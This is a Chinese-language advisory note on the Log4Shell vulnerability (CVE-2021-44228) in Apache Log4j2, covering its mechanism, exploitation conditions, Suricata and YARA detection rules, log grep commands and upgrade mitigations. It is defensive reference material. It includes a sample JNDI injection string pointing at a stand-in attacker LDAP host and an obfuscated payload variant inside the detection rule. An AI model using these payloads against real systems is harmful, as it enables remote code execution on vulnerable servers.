# CVE-2021-44228 — Log4Shell

## 基本信息
- **CVE ID**: CVE-2021-44228
- **CVSS**: 10.0 (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H)
- **影响版本**: Apache Log4j2 2.0-beta9 ~ 2.14.1
- **修复版本**: 2.15.0 (临时) / 2.17.1 (推荐最低)
- **发现时间**: 2021-12-09
- **类型**: JNDI 注入 → 远程代码执行

---

## 漏洞原理

Log4j2 在记录日志时会解析 `${...}` 表达式（称为 Lookup）。
攻击者在任意被记录的字段（User-Agent/X-Forwarded-For/用户名等）中插入：

```
${jndi:ldap://attacker.com/a}
```

Log4j2 主动向攻击者控制的 LDAP 服务器发起连接，获取并**加载远程 Java 类**，实现 RCE。

### 触发链
```
用户输入 → 应用日志记录 → Log4j2 解析 ${jndi:...}
→ JNDI lookup → LDAP/RMI/DNS 请求
→ 远程类加载 → 任意代码执行
```

---

## 利用条件
1. 应用使用 Log4j2 2.14.1 及以下版本
2. 用户可控数据被 Log4j2 记录（HTTP Header/参数/用户名等）
3. 目标服务器可出站访问攻击者 LDAP/DNS（网络层）
4. Java 版本 < 8u191 / 11.0.1（高版本默认禁止远程类加载，但 DNS 探测仍可用）

---

## 检测点

### 流量检测
```
# Suricata 规则
alert http any any -> any any (
    msg:"Log4Shell JNDI Injection Attempt";
    flow:to_server,established;
    content:"${jndi:"; nocase;
    sid:2034647; rev:2;
)
```

### YARA 规则（内存/日志）
```yara
rule Log4Shell_JNDI_Payload {
    strings:
        $j1 = "${jndi:" ascii nocase
        $j2 = "ldap://" ascii nocase
        $j3 = "rmi://" ascii nocase
        $j4 = "${${::-j}${::-n}${::-d}${::-i}:" ascii nocase  // 混淆变体
    condition:
        any of them
}
```

### 日志关键字
```
grep -riE '\$\{jndi:(ldap|rmi|dns|iiop)' /var/log/
grep -riE '\$\{.*\$\{' /var/log/  # 嵌套混淆
```

---

## 修复方案

### 优先（升级）
```xml
<!-- Maven pom.xml -->
<dependency>
    <groupId>org.apache.logging.log4j</groupId>
    <artifactId>log4j-core</artifactId>
    <version>2.17.1</version>  <!-- 最低推荐版本 -->
</dependency>
```

### 临时缓解（不升级时）
```bash
# JVM 参数（Java 8u121+）
-Dlog4j2.formatMsgNoLookups=true
# 环境变量
LOG4J_FORMAT_MSG_NO_LOOKUPS=true
# 防火墙: 阻断出站 LDAP/RMI (389/636/1099)
```

---

## 参考
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- Apache: https://logging.apache.org/log4j/2.x/security.html
- CISA KEV: 已加入已知利用漏洞目录
